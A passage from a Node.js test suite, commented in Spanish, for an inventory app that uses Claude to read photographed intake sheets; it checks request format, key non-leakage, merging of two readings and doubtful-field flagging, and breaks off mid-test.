/**
 * STOCK-LIGHT — Test Suite T-089: Claude lee la hoja, el responsable confirma y queda guardada
 *
 * Cubre los 13 puntos de aceptación del ticket T-089 más seguridad T-087 (sesiones, permisos,
 * opciones hostiles del navegador e inyección de fórmulas).
 * Ninguna llamada real a la IA, ni fotos/nombres/claves reales.
 *
 * Ejecutable: node test/t089_claude_lee_hoja.test.js
 */
'use strict';

const assert = require('assert');
const fs = require('fs');
const path = require('path');
const vm = require('vm');
const zlib = require('zlib');

const codigoMod = require('../src/Código');
const nucleo = require('../src/HojasNucleo');
const { crearHojasService_, HOJAS_CARPETA_DRIVE_ } = require('../src/HojasService');
const agenteMod = require('../src/agente/AgenteService');
const configMod = require('../src/ConfiguracionService');
const { PERMISOS_API, conContextoDePrueba_, crearServicioAcceso_ } = require('../src/Seguridad');
const { crearEntorno } = require('./helpers/mockSheets');

const ROOT_DIR = path.resolve(__dirname, '..');
const SRC_DIR = path.join(ROOT_DIR, 'src');
const FIXTURES_DIR = path.join(__dirname, 'fixtures', 'hojas');

const CLAVE_PRUEBA = 'sk-ant-prueba-ficticia-no-real-999999';
const JPEG_VALIDO = '/9j/4AAQSkZJRgABAQAAAQABAAD/2wBDAAgGBgcGBQgHBwcJCQgKDBQNDAsLDBkSEw8UHRofHh0aHBwgJC4nICIsIxwcKDcpLDAxNDQ0Hyc5PTgyPC4zNDL/wAALCAABAAEBAREA/8QAFAABAAAAAAAAAAAAAAAAAAAACf/EABQQAQAAAAAAAAAAAAAAAAAAAAD/2gAIAQEAAD8AVN//2Q==';

function crearPropsMock(inicial = {}) {
  const mapa = Object.assign({
    AGENTE_ACTIVO: 'SI',
    ANTHROPIC_API_KEY: CLAVE_PRUEBA,
    AGENTE_MODELO: 'claude-haiku-5-5',
    AGENTE_MODELO_REVISION: 'claude-sonnet-5-5',
    HOJAS_MODELO: 'claude-sonnet-5-5',
    AGENTE_TOPE_USD_MES: '25',
    URL_APP: 'https://script.google.com/macros/s/TEST/exec'
  }, inicial);
  return {
    getProperty: (k) => (Object.prototype.hasOwnProperty.call(mapa, k) ? mapa[k] : null),
    setProperty: (k, v) => { mapa[k] = String(v); },
    deleteProperty: (k) => { delete mapa[k]; },
    _mapa: mapa
  };
}

function crearDriveMock(opts = {}) {
  const carpetas = new Map();
  const archivos = [];
  let seq = 1;
  return {
    _archivos: archivos,
    _carpetas: carpetas,
    getFolderById(id) {
      if (opts.fallar) throw new Error('Drive indisponible');
      for (const f of carpetas.values()) {
        if (f.getId() === id) return f;
      }
      throw new Error('Carpeta no encontrada');
    },
    getFoldersByName(nombre) {
      if (opts.fallar) throw new Error('Drive indisponible');
      const found = carpetas.has(nombre) ? [carpetas.get(nombre)] : [];
      let idx = 0;
      return {
        hasNext: () => idx < found.length,
        next: () => found[idx++]
      };
    },
    createFolder(nombre) {
      if (opts.fallar) throw new Error('Drive indisponible');
      const id = 'DRV-FOLD-' + (seq++);
      const folder = {
        getId: () => id,
        getName: () => nombre,
        createFile(a, b, c) {
          if (opts.fallarArchivo) throw new Error('Error al guardar foto en Drive');
          const fid = 'DRV-FILE-' + (seq++);
          const nombreFile = typeof a === 'string' ? a : (a && a.nombre ? a.nombre : 'foto.jpg');
          const rec = { id: fid, nombre: nombreFile, tipo: c || (a && a.tipo) || 'image/jpeg', compartido: false };
          archivos.push(rec);
          return { getId: () => fid, getName: () => nombreFile };
        }
      };
      carpetas.set(nombre, folder);
      return folder;
    }
  };
}

function crearUtilitiesMock() {
  return {
    base64Decode: (b64) => Buffer.from(b64, 'base64'),
    newBlob: (bytes, tipo, nombre) => ({ bytes, tipo, nombre })
  };
}

function crearRespAnthropic(campos, usage = { input_tokens: 1200, output_tokens: 300 }, stopReason = 'end_turn') {
  return {
    getResponseCode: () => 200,
    getContentText: () => JSON.stringify({
      id: 'msg_test',
      type: 'message',
      stop_reason: stopReason,
      usage,
      content: [{ type: 'text', text: JSON.stringify({ campos }) }]
    })
  };
}

function crearDatosEntradaBasicos(override = {}) {
  const campos = [
    { id: 'cab0', tipo: 'digito', campo: 'fecha', posicion: 0 },
    { id: 'cab1', tipo: 'digito', campo: 'fecha', posicion: 1 },
    { id: 'cab2', tipo: 'digito', campo: 'fecha', posicion: 2 },
    { id: 'cab3', tipo: 'digito', campo: 'fecha', posicion: 3 },
    { id: 'cab4', tipo: 'digito', campo: 'fecha', posicion: 4 },
    { id: 'cab5', tipo: 'digito', campo: 'fecha', posicion: 5 },
    { id: 'cab6', tipo: 'digito', campo: 'agricultor', posicion: 0 },
    { id: 'cab7', tipo: 'digito', campo: 'agricultor', posicion: 1 },
    { id: 'cab8', tipo: 'digito', campo: 'hoja', posicion: 0 },
    { id: 'f1c1', tipo: 'cajas', fila: 1, columna: 'CAJAS MADERA' },
    { id: 'f1c3', tipo: 'kilos', fila: 1, columna: 'KG BRUTOS' },
    { id: 'sigue', tipo: 'rodeado' }
  ];
  return Object.assign({
    codigo: 'HTORO-v9',
    version_lector: 3,
    laminas: [JPEG_VALIDO],
    hoja: JPEG_VALIDO,
    campos,
    filas: [{ fila: 1, producto: 'Tomate Ficticio GGG', leer: ['CAJAS MADERA', 'KG BRUTOS'], x: [], pale: 'EURO', avisos: [] }],
    avisos: []
  }, override);
}

function camposOkEntrada(fechaDdMmAa = '201226', ag = '42', hojaN = '1', cajas = '45', kilos = '540', sigue = 'NO') {
  return [
    { id: 'cab0', valor: fechaDdMmAa[0], seguro: true, tachado: false },
    { id: 'cab1', valor: fechaDdMmAa[1], seguro: true, tachado: false },
    { id: 'cab2', valor: fechaDdMmAa[2], seguro: true, tachado: false },
    { id: 'cab3', valor: fechaDdMmAa[3], seguro: true, tachado: false },
    { id: 'cab4', valor: fechaDdMmAa[4], seguro: true, tachado: false },
    { id: 'cab5', valor: fechaDdMmAa[5], seguro: true, tachado: false },
    { id: 'cab6', valor: ag[0] || '', seguro: true, tachado: false },
    { id: 'cab7', valor: ag[1] || '', seguro: true, tachado: false },
    { id: 'cab8', valor: hojaN, seguro: true, tachado: false },
    { id: 'f1c1', valor: cajas, seguro: true, tachado: false },
    { id: 'f1c3', valor: kilos, seguro: true, tachado: false },
    { id: 'sigue', valor: sigue, seguro: true, tachado: false }
  ];
}

function crearServicioPrueba({ propsInicial, urlFetchApp, driveApp, hoy = '2026-12-20T18:30:00Z', preparar = true, agricultores = [] } = {}) {
  const env = crearEntorno();
  const props = crearPropsMock(propsInicial);
  const drive = driveApp || crearDriveMock();
  const reloj = () => new Date(hoy);
  const svc = crearHojasService_({
    repository: env.repo,
    lockService: env.lockService,
    propertiesService: props,
    driveApp: drive,
    utilities: crearUtilitiesMock(),
    urlFetchApp: urlFetchApp || { fetchAll: () => [crearRespAnthropic([]), crearRespAnthropic([])] },
    reloj
  });
  if (preparar) {
    svc.prepararHojasMuelle();
    if (agricultores.length > 0) {
      env.repo.appendRecords('AGRICULTORES', agricultores);
    }
  }
  return { env, props, drive, svc, reloj };
}

function cargarFixtureGris(archivo) {
  const b = zlib.gunzipSync(fs.readFileSync(path.join(FIXTURES_DIR, archivo)));
  const width = b.readUInt32LE(0);
  const height = b.readUInt32LE(4);
  const data = new Uint8ClampedArray(width * height * 4);
  for (let i = 0; i < width * height; i++) {
    data[i * 4] = data[i * 4 + 1] = data[i * 4 + 2] = b[8 + i];
    data[i * 4 + 3] = 255;
  }
  return { data, width, height };
}

function crearDomLeerHoja(opciones = {}) {
  const porId = new Map();
  const drawCalls = [];
  const fillRectCalls = [];
  const fillTextCalls = [];
  const toDataUrlCalls = [];

  class FakeClassList {
    constructor() { this._s = new Set(); }
    add(...c) { c.forEach(x => x && this._s.add(x)); }
    remove(...c) { c.forEach(x => this._s.delete(x)); }
    toggle(c, f) { if (f === undefined) { if (this._s.has(c)) { this._s.delete(c); return false; } this._s.add(c); return true; } if (f) this._s.add(c); else this._s.delete(c); return !!f; }
    contains(c) { return this._s.has(c); }
    toString() { return Array.from(this._s).join(' '); }
  }
  class FakeEl {
    constructor(tag) {
      this.tagName = String(tag || 'div').toUpperCase();
      this.id = '';
      this._classList = new FakeClassList();
      this.children = [];
      this.attributes = {};
      this.listeners = {};
      this.disabled = false;
      this.value = '';
      this.files = [];
      this.open = false;
      this._textContent = '';
      this.width = 0;
      this.height = 0;
    }
    get classList() { return this._classList; }
    get className() { return this._classList.toString(); }
    set className(v) { this._classList._s = new Set(String(v || '').split(/\s+/).filter(Boolean)); }
    get textContent() { return this.children.length ? this._textContent + this.children.map(c => c.textContent).join(' ') : this._textContent; }
    set textContent(v) { this._textContent = String(v == null ? '' : v); this.children = []; }
    setAttribute(k, v) { this.attributes[k] = String(v); if (k === 'id') { this.id = String(v); porId.set(this.id, this); } }
    getAttribute(k) { return this.attributes[k] !== undefined ? this.attributes[k] : null; }
    appendChild(ch) {
      this.children.push(ch);
      if (ch.id) porId.set(ch.id, ch);
      if (ch.tagName === 'SCRIPT' && ch._textContent) {
        vm.runInThisContext('(function (window, self, globalThis, document, module, exports, define) {' + ch._textContent + '\n})')(sandbox, sandbox, sandbox, document);
      }
      return ch;
    }
    addEventListener(e, fn) { (this.listeners[e] = this.listeners[e] || []).push(fn); }
    dispatchEvent(e) { (this.listeners[e] || []).forEach(fn => fn({ target: this })); }
    click() { this.dispatchEvent('click'); }
    findAll(pred) {
      const out = [];
      const walk = (n) => { if (pred(n)) out.push(n); n.children.forEach(walk); };
      walk(this);
      return out;
    }
    toDataURL(mime, calidad) {
      toDataUrlCalls.push({ canvas: this, mime, calidad, width: this.width, height: this.height });
      return 'data:image/jpeg;base64,' + JPEG_VALIDO;
    }
    getContext(tipo) {
      if (this.tagName !== 'CANVAS' || tipo !== '2d') return null;
      const selfC = this;
      const ctx = {
        fillStyle: '',
        font: '',
        fillRect(x, y, w, h) { fillRectCalls.push({ canvas: selfC, fillStyle: ctx.fillStyle, x, y, w, h }); },
        fillText(t, x, y) { fillTextCalls.push({ canvas: selfC, fillStyle: ctx.fillStyle, font: ctx.font, t, x, y }); },
        drawImage(...args) { drawCalls.push({ canvas: selfC, args }); },
        createImageData: (w, h) => ({ width: w, height: h, data: new Uint8ClampedArray(w * h * 4) }),
        putImageData: () => {},
        getImageData: (x, y, w, h) => {
          if (typeof opciones.getImageData === 'function') return opciones.getImageData(x, y, w, h, selfC);
          return { width: w, height: h, data: new Uint8ClampedArray(w * h * 4).fill(220) };
        }
      };
      return ctx;
    }
  }

  const ids = [
    'viewLeerHoja', 'btnLeerHojaVolver', 'lhEstadoCabecera', 'lhAvisoPruebas', 'lhAvisoSinGuardar',
    'lhAvisoSinGuardarTxt', 'btnLhSeguirRevisando', 'btnLhSalirIgual', 'lhCargandoLector',
    'lhErrorLector', 'lhErrorLectorTexto', 'btnLhReintentarLector', 'lhAccionesInicio',
    'lhInputCamara', 'lhInputGaleria', 'btnLhHacerFoto', 'btnLhElegirFoto', 'lhLeyendo',
    'lhLeyendoTitulo', 'lhLeyendoSub', 'lhErrorResultado', 'lhErrorTexto', 'btnLhRepetirError',
    'lhResultado', 'lhBarraCola', 'lhResCodigo', 'lhResCodigoPeq', 'lhResCuenta', 'btnLhLeerOtra', 'lhResAvisosBox',
    'lhResGuardadaBox', 'lhRevisionPanel', 'lhRevCabecera', 'lhRevDudas', 'lhRevSumas',
    'lhResFilas', 'lhResCabecera', 'lhResSigue', 'lhResHojaCompleta', 'lhAnadirFilaWrap',
    'btnLhAnadirFila', 'lhFormAnadirFila', 'lhAnadirProd', 'lhAnadirCol', 'lhAnadirCajas',
    'lhAnadirKilos', 'lhAnadirPale', 'lhAnadirAgricultor', 'lhAnadirFechaEntrada',
    'lhAnadirHechas', 'lhAnadirDestrio',
    'btnLhConfirmarAnadir', 'lhGuardarAvisos', 'lhGuardarAvisosLista', 'btnLhCancelarAvisos',
    'btnLhGuardarDeTodosModos', 'lhResAccionesPie', 'btnLhSaltarHoja', 'btnLhGuardarHoja',
    'btnLhLeerOtraPie', 'lhResumenLote', 'lhResumenLoteTexto', 'lhResumenLoteErrores',
    'btnLhLoteOtras', 'lhHistorialSection', 'lhResumenMetricas', 'lhAnularBox', 'lhAnularTitulo',
    'lhAnularMotivo', 'btnLhAnularCancelar', 'btnLhAnularConfirmar', 'lhHistorialLista'
  ];
  ids.forEach(id => { const e = new FakeEl('div'); e.id = id; porId.set(id, e); });

  const document = {
    readyState: 'complete',
    head: new FakeEl('head'),
    body: new FakeEl('body'),
    documentElement: new FakeEl('html'),
    getElementById: (id) => porId.get(id) || null,
    createElement: (tag) => new FakeEl(tag),
    addEventListener: () => {}
  };

  const sandbox = {
    console, Math, Number, String, Boolean, Array, Object, Date, RegExp, Error, TypeError,
    Promise, JSON, Uint8Array, Uint16Array, Uint8ClampedArray, Int32Array, Float32Array,
    Float64Array, ArrayBuffer, setTimeout, clearTimeout, document,
    requestAnimationFrame: (cb) => setImmediate(cb),
    URL: { createObjectURL: () => 'blob:test', revokeObjectURL: () => {} },
    Image: function FakeImage() {
      const img = { naturalWidth: 0, naturalHeight: 0, width: 0, height: 0, onload: null, onerror: null };
      Object.defineProperty(img, 'src', {
        set() { setImmediate(() => { if (img.onerror) img.onerror(new Error('Imagen ilegible')); }); }
      });
      return img;
    },
    ImageData: function (d, w, h) { this.data = d; this.width = w; this.height = h; }
  };
  if (opciones.createImageBitmap) sandbox.createImageBitmap = opciones.createImageBitmap;
  sandbox.window = sandbox;
  sandbox.self = sandbox;
  sandbox.globalThis = sandbox;
  vm.createContext(sandbox);
  if (opciones.SLBridge) sandbox.window.SLBridge = opciones.SLBridge;

  const html = fs.readFileSync(path.join(SRC_DIR, 'ui', 'leer-hoja.html'), 'utf8');
  const m = html.match(/<script>([\s\S]*?)<\/script>/);
  assert.ok(m);
  vm.runInContext(m[1], sandbox);

  return { sandbox, document, SLLeerHoja: sandbox.window.SLLeerHoja, drawCalls, fillRectCalls, fillTextCalls, toDataUrlCalls };
}

let passed = 0;
let failed = 0;
const queue = [];
function runTest(nombre, fn) { queue.push({ nombre, fn }); }

// ============================================================================
// 1. Petición: 2 llamadas en paralelo, imágenes antes del texto, esquema exacto,
//    sin temperature/top_p/top_k, y la clave nunca aparece en respuestas/hojas/logs
// ============================================================================
runTest('1. Petición: fetchAll en paralelo, imágenes antes del texto, esquema exacto, sin temperature y sin filtrar clave', () => {
  const peticiones = [];
  const camposOk = camposOkEntrada();
  const urlFetchApp = {
    fetchAll(reqs) {
      peticiones.push(reqs);
      return [
        crearRespAnthropic(camposOk, { input_tokens: 1500, output_tokens: 250 }),
        crearRespAnthropic(camposOk, { input_tokens: 1800, output_tokens: 260 })
      ];
    }
  };
  const { env, drive, svc } = crearServicioPrueba({
    urlFetchApp,
    agricultores: [{ numero: '42', nombre: 'Agricultor Ficticio 42', activo: true }]
  });

  const resp = conContextoDePrueba_('EncargadoUno', 'ENCARGADO', () => svc.leerHoja(crearDatosEntradaBasicos()));
  assert.strictEqual(resp.ok, true);
  assert.strictEqual(peticiones.length, 1, 'Debe usar fetchAll una vez');
  assert.strictEqual(peticiones[0].length, 2, 'fetchAll debe enviar 2 peticiones en paralelo (A y B)');

  const reqA = peticiones[0][0];
  const reqB = peticiones[0][1];
  const bodyA = JSON.parse(reqA.payload);
  const bodyB = JSON.parse(reqB.payload);

  // Cabeceras: sin cabecera beta
  assert.strictEqual(reqA.headers['x-api-key'], CLAVE_PRUEBA);
  assert.strictEqual(reqA.headers['anthropic-beta'], undefined);
  assert.strictEqual(reqB.headers['anthropic-beta'], undefined);

  // Modelo, max_tokens y ausencia de temperature / top_p / top_k
  for (const body of [bodyA, bodyB]) {
    assert.strictEqual(body.model, 'claude-sonnet-5-5');
    assert.strictEqual(body.max_tokens, 8000);
    assert.strictEqual(body.temperature, undefined, 'No debe enviar temperature');
    assert.strictEqual(body.top_p, undefined, 'No debe enviar top_p');
    assert.strictEqual(body.top_k, undefined, 'No debe enviar top_k');

    // Imágenes primero y texto después
    const content = body.messages[0].content;
    assert.strictEqual(content[0].type, 'image', 'Primero deben ir las imágenes');
    assert.strictEqual(content[0].source.media_type, 'image/jpeg');
    assert.strictEqual(content[content.length - 1].type, 'text', 'Después debe ir el texto');
    assert.ok(content[content.length - 1].text.includes(nucleo.HOJAS_PROMPT_BASE_), 'Debe llevar las instrucciones exactas C.6');

    // Esquema exacto sin minimum/maximum/uniones y con additionalProperties: false
    const fmt = body.output_config && body.output_config.format;
    assert.strictEqual(fmt.type, 'json_schema');
    assert.strictEqual(fmt.schema.additionalProperties, false);
    assert.strictEqual(fmt.schema.properties.campos.items.additionalProperties, false);
    const schemaTxt = JSON.stringify(fmt.schema);
    assert.strictEqual(schemaTxt.includes('"minimum"'), false);
    assert.strictEqual(schemaTxt.includes('"maximum"'), false);
    assert.strictEqual(schemaTxt.includes('"oneOf"'), false);
    assert.strictEqual(schemaTxt.includes('"anyOf"'), false);
  }

  // Lectura A lleva añadido de láminas; Lectura B lleva añadido de hoja entera con fila y producto
  assert.ok(bodyA.messages[0].content[1].text.includes('Cada recorte lleva su id en rojo a la izquierda.'));
  assert.ok(bodyB.messages[0].content[1].text.includes('Es la hoja entera. Busca cada casilla por su fila y su columna.'));
  assert.ok(bodyB.messages[0].content[1].text.includes('Tomate Ficticio GGG'));
  assert.ok(bodyB.messages[0].content[1].text.includes('fecha, cifra 1'));

  // Foto guardada en Drive con patrón AAAA-MM-DD_HHMM_<codigo>_<id_lectura>.jpg y sin compartir
  assert.strictEqual(drive._archivos.length, 1);
  assert.match(drive._archivos[0].nombre, /^2026-12-20_\d{4}_HTORO-v9_LEC-.*\.jpg$/);
  assert.strictEqual(drive._archivos[0].compartido, false);

  // La clave NO aparece en respuestas, ni en HOJAS_LECTURAS, ni en LOG_IA
  const todoSerializado = JSON.stringify({
    resp,
    lecturas: env.repo.getHojasLecturas(),
    logIa: env.repo.readTable('LOG_IA')
  });
  assert.strictEqual(todoSerializado.includes(CLAVE_PRUEBA), false, 'La clave API nunca debe filtrarse');
});

// ============================================================================
// 2. Juntar lecturas: >= 22 casos (coinciden, difieren, inseguro, tachado,
//    vacío, 1.870/1870, 5/1, letras en cajas, id inventado/repetido/ausente, fila tachada)
// ============================================================================
runTest('2. Juntar lecturas: 22 casos en HojasNucleo (normalización, seguridad, descartes y fila tachada)', () => {
  const metas = [
    { id: 'f1c1', tipo: 'cajas', fila: 1 },    // 1. coinciden seguros
    { id: 'f1c2', tipo: 'kilos', fila: 1 },    // 2. 1.870 vs 1870 -> normaliza igual y seguro
    { id: 'f2c1', tipo: 'cajas', fila: 2 },    // 3. no coinciden -> dudoso, propone A si ambos seguros
    { id: 'f2c2', tipo: 'cajas', fila: 2 },    // 4. coinciden pero A insegura -> dudoso
    { id: 'f3c1', tipo: 'cajas', fila: 3 },    // 5. coinciden pero B insegura -> dudoso
    { id: 'f3c2', tipo: 'cajas', fila: 3 },    // 6. tachado en A -> dudoso
    { id: 'f4c1', tipo: 'cajas', fila: 4 },    // 7. tachado en B -> dudoso
    { id: 'f4c2', tipo: 'cajas', fila: 4 },    // 8. vacío en ambas -> dudoso
    { id: 'f5c1', tipo: 'cajas', fila: 5 },    // 9. vacío en A, válido en B -> dudoso, propone B
    { id: 'f5c2', tipo: 'fecha', fila: 5 },    // 10. fecha 5/1 vs 05/01 -> normaliza 05/01 seguro
    { id: 'f6c1', tipo: 'cajas', fila: 6 },    // 11. letras en cajas ('12a') -> inválido, dudoso
    { id: 'f6c2', tipo: 'kilos', fila: 6 },    // 12. coma decimal '120,5' vs '120,5' -> seguro
    { id: 'cab0', tipo: 'digito', campo: 'fecha', posicion: 0 }, // 13. dígito > 1 cifra -> inválido, dudoso
    { id: 'cab1', tipo: 'digito', campo: 'fecha', posicion: 1 }, // 14. dígito válido coincidente
    { id: 'f7c1', tipo: 'agricultor', fila: 7 }, // 15. agricultor válido '76'
    { id: 'f7c2', tipo: 'agricultor', fila: 7 }, // 16. agricultor 4 cifras '1234' -> inválido
    { id: 'sigue', tipo: 'rodeado' },          // 17. 'si' vs 'SI' -> seguro 'SI'
    { id: 'f8c1', tipo: 'cajas', fila: 8 },    // 18. A insegura, B segura distinta -> propone B
    { id: 'f8c2', tipo: 'cajas', fila: 8 },    // 19. ausente en respuesta IA -> dudoso vacío
    { id: 'f9c1', tipo: 'cajas', fila: 9 },    // 20. fila 9 toda tachada (1/2)
    { id: 'f9c2', tipo: 'kilos', fila: 9 },    // 21. fila 9 toda tachada (2/2) -> filas_tachadas incluye 9
    { id: 'f10c1', tipo: 'texto', fila: 10 }   // 22. texto libre coincidente seguro
  ];

  // Pasar por extraerCamposRespuestaIa_ para verificar descarte de id inventado y repetido
  const rawA = crearRespAnthropic([
    { id: 'f1c1', valor: ' 45 ', seguro: true, tachado: false },
    { id: 'f1c2', valor: '1.870', seguro: true, tachado: false },
    { id: 'f2c1', valor: '32', seguro: true, tachado: false },
    { id: 'f2c2', valor: '20', seguro: false, tachado: false },
    { id: 'f3c1', valor: '15', seguro: true, tachado: false },
    { id: 'f3c2', valor: '18', seguro: true, tachado: true },
    { id: 'f4c1', valor: '25', seguro: true, tachado: false },
    { id: 'f4c2', valor: '', seguro: false, tachado: false },
    { id: 'f5c1', valor: '', seguro: false, tachado: false },
    { id: 'f5c2', valor: '5/1', seguro: true, tachado: false },
    { id: 'f6c1', valor: '12a', seguro: true, tachado: false },
    { id: 'f6c2', valor: '120,5', seguro: true, tachado: false },
    { id: 'cab0', valor: '12', seguro: true, tachado: false },
    { id: 'cab1', valor: '9', seguro: true, tachado: false },
    { id: 'f7c1', valor: '76', seguro: true, tachado: false },
    { id: 'f7c2', valor: '1234', seguro: true, tachado: false },
    { id: 'sigue', valor: 'si', seguro: true, tachado: false },
    { id: 'f8c1', valor: '40', seguro: false, tachado: false },
    // f8c2 ausente a propósito
    { id: 'f9c1', valor: '10', seguro: true, tachado: true },
    { id: 'f9c2', valor: '100', seguro: true, tachado: true },
    { id: 'f10c1', valor: 'LOTE PRUEBA', seguro: true, tachado: false },
    { id: 'f1c1', valor: '999', seguro: true, tachado: false }, // repetido -> debe descartarse
    { id: 'inventado99', valor: '55', seguro: true, tachado: false } // inventado -> debe descartarse
  ]);

  const rawB = crearRespAnthropic([
    { id: 'f1c1', valor: '45', seguro: true, tachado: false },
    { id: 'f1c2', valor: '1870', seguro: true, tachado: false },
    { id: 'f2c1', valor: '35', seguro: true, tachado: false },
    { id: 'f2c2', valor: '20', seguro: true, tachado: false },
    { id: 'f3c1', valor: '15', seguro: false, tachado: false },
    { id: 'f3c2', valor: '18', seguro: true, tachado: false },
    { id: 'f4c1', valor: '25', seguro: true, tachado: true },
    { id: 'f4c2', valor: '', seguro: false, tachado: false },
    { id: 'f5c1', valor: '88', seguro: true, tachado: false },
    { id: 'f5c2', valor: '05/01', seguro: true, tachado: false },
    { id: 'f6c1', valor: '12a', seguro: true, tachado: false },
    { id: 'f6c2', valor: '120,5', seguro: true, tachado: false },
    { id: 'cab0', valor: '12', seguro: true, tachado: false },
    { id: 'cab1', valor: '9', seguro: true, tachado: false },
    { id: 'f7c1', valor: '76', seguro: true, tachado: false },
    { id: 'f7c2', valor: '1234', seguro: true, tachado: false },
    { id: 'sigue', valor: 'SI', seguro: true, tachado: false },
    { id: 'f8c1', valor: '41', seguro: true, tachado: false },
    // f8c2 ausente a propósito
    { id: 'f9c1', valor: '10', seguro: true, tachado: true },
    { id: 'f9c2', valor: '100', seguro: true, tachado: true },
    { id: 'f10c1', valor: 'LOTE PRUEBA', seguro: true, tachado: false }
  ]);

  const exA = nucleo.extraerCamposRespuestaIa_(JSON.parse(rawA.getContentText()), metas);
  const exB = nucleo.extraerCamposRespuestaIa_(JSON.parse(rawB.getContentText()), metas);
  assert.strictEqual(exA.ok, true);
  assert.strictEqual(exA.mapa.inventado99, undefined, 'Debe descartar id inventado');
  assert.strictEqual(exA.mapa.f1c1.valor, ' 45 ', 'Debe descartar el id repetido y conservar el primero');

  const f = nucleo.juntarLecturasHoja_(metas, exA, exB);
  const c = f.campos;

  assert.deepStrictEqual(c.f1c1, { a: '45', b: '45', p: '45', d: false });
  assert.deepStrictEqual(c.f1c2, { a: '1870', b: '1870', p: '1870', d: false });
  assert.deepStrictEqual(c.f2c1, { a: '32', b: '35', p: '32', d: true });
  assert.strictEqual(c.f2c2.d, true);
  assert.strictEqual(c.f3c1.d, true);
  assert.strictEqual(c.f3c2.d, true);
  assert.strictEqual(c.f4c1.d, true);
  // También vacío seguro en ambas (p.ej. casilla realmente en blanco o rodeado vacío) -> seguro ''
  const exVacOk = nucleo.extraerCamposRespuestaIa_(JSON.parse(crearRespAnthropic([{ id: 'sigue', valor: '', seguro: true, tachado: false }]).getContentText()), [{ id: 'sigue', tipo: 'rodeado' }]);
  const fVacOk = nucleo.juntarLecturasHoja_([{ id: 'sigue', tipo: 'rodeado' }], exVacOk, exVacOk);
  assert.deepStrictEqual(fVacOk.campos.sigue, { a: '', b: '', p: '', d: false });
  assert.deepStrictEqual(c.f4c2, { a: '', b: '', p: '', d: true });
  assert.deepStrictEqual(c.f5c1, { a: '', b: '88', p: '88', d: true });
  assert.deepStrictEqual(c.f5c2, { a: '05/01', b: '05/01', p: '05/01', d: false });
  assert.strictEqual(c.f6c1.d, true, 'Letras en cajas debe ser dudoso');
  assert.deepStrictEqual(c.f6c2, { a: '120,5', b: '120,5', p: '120,5', d: false });
  assert.strictEqual(c.cab0.d, true, 'Dígito de 2 cifras debe ser dudoso');
  assert.deepStrictEqual(c.cab1, { a: '9', b: '9', p: '9', d: false });
  assert.deepStrictEqual(c.f7c1, { a: '76', b: '76', p: '76', d: false });
  assert.strictEqual(c.f7c2.d, true, 'Agricultor de 4 cifras debe ser dudoso');
  assert.deepStrictEqual(c.sigue, { a: 'SI', b: 'SI', p: 'SI', d: false });
  assert.deepStrictEqual(c.f8c1, { a: '40', b: '41', p: '41', d: true }, 'Si B es segura y A no, propone B');
  assert.deepStrictEqual(c.f8c2, { a: '', b: '', p: '', d: true }, 'Ausente cuenta como no leído (dudoso)');
  assert.strictEqual(c.f10c1.d, false);
  assert.deepStrictEqual(f.filas_tachadas, [9], 'Fila con todos sus números tachados va a filas_tachadas');
});

// ============================================================================
// 3. Un error nunca pasa callado: recorrer todos los campos de una hoja
// ============================================================================
runTest('3. Un error nunca pasa callado: diferir en 1 dígito en cualquier campo lo marca dudoso', () => {
  const datos = crearDatosEntradaBasicos();
  const baseA = camposOkEntrada('201226', '42', '1', '155', '1860', 'NO');

  // Primero comprobar que cuando A == B todos son seguros (0 dudas)
  const exBase = nucleo.extraerCamposRespuestaIa_(JSON.parse(crearRespAnthropic(baseA).getContentText()), datos.campos);
  const fLimpio = nucleo.juntarLecturasHoja_(datos.campos, exBase, exBase);
  assert.strictEqual(fLimpio.dudas, 0);

  // Recorrer TODOS los campos de la hoja mutando 1 solo dígito/valor en B
  for (let i = 0; i < baseA.length; i++) {
    const mutB = baseA.map((item, idx) => {
      if (idx !== i) return item;
      let nuevo = item.valor === 'NO' ? 'SI' : String((Number(item.valor) + 1) % (item.valor.length === 1 ? 10 : 999));
      if (nuevo === item.valor) nuevo = '9';
      return Object.assign({}, item, { valor: nuevo });
    });
    const exB = nucleo.extraerCamposRespuestaIa_(JSON.parse(crearRespAnthropic(mutB).getContentText()), datos.campos);
    const fusion = nucleo.juntarLecturasHoja_(datos.campos, exBase, exB);
    const id = baseA[i].id;
    assert.strictEqual(fusion.campos[id].d, true, `El campo ${id} debe salir dudoso si A y B difieren`);
    assert.strictEqual(fusion.dudas, 1, `Solo debe haber 1 duda cuando solo difiere ${id}`);
  }
});

// ============================================================================
// 4. Fallos: cae A, cae B, caen las dos, JSON roto, max_tokens, tope alcanzado,
//    IA apagada, sin clave y fallo de Drive -> en todos se puede escribir a mano y guardar
// ============================================================================
runTest('4. Fallos (A, B, ambas, JSON roto, max_tokens, tope, apagada, sin clave, Drive): siempre deja editar y guardar', () => {
  const camposOk = camposOkEntrada();
  const err500 = { getResponseCode: () => 500, getContentText: () => '{"error":{"message":"internal"}}' };
  const jsonRoto = { getResponseCode: () => 200, getContentText: () => JSON.stringify({ content: [{ type: 'text', text: '{"campos":[{"id":"f1c1"' }], usage: { input_tokens: 100, output_tokens: 50 } }) };
  const cortadaMaxTok = crearRespAnthropic(camposOk, { input_tokens: 1000, output_tokens: 8000 }, 'max_tokens');

  const casos = [
    { nombre: 'cae A', fetch: () => [err500, crearRespAnthropic(camposOk)], esperaTodasDudas: true, esperaSinIa: false },
    { nombre: 'cae B', fetch: () => [crearRespAnthropic(camposOk), err500], esperaTodasDudas: true, esperaSinIa: false },
    { nombre: 'caen ambas', fetch: () => [err500, err500], esperaTodasDudas: true, esperaSinIa: true },
    { nombre: 'JSON roto', fetch: () => [jsonRoto, jsonRoto], esperaTodasDudas: true, esperaSinIa: true },
    { nombre: 'cortada por max_tokens', fetch: () => [cortadaMaxTok, cortadaMaxTok], esperaTodasDudas: true, esperaSinIa: true },
    { nombre: 'IA apagada', props: { AGENTE_ACTIVO: 'NO' }, fetch: () => { throw new Error('No debe llamar a IA'); }, esperaTodasDudas: true, esperaSinIa: true },
    { nombre: 'sin clave', props: { ANTHROPIC_API_KEY: '' }, fetch: () => { throw new Error('No debe llamar a IA'); }, esperaTodasDudas: true, esperaSinIa: true },
    { nombre: 'tope mensual alcanzado', props: { AGENTE_TOPE_USD_MES: '0.00' }, fetch: () => { throw new Error('No debe llamar a IA'); }, esperaTodasDudas: true, esperaSinIa: true },
    { nombre: 'fallo Drive', driveFail: true, fetch: () => [crearRespAnthropic(camposOk), crearRespAnthropic(camposOk)], esperaTodasDudas: false, esperaSinIa: false }
  ];

  for (const caso of casos) {
    const drive = crearDriveMock({ fallarArchivo: Boolean(caso.driveFail) });
    const { svc } = crearServicioPrueba({
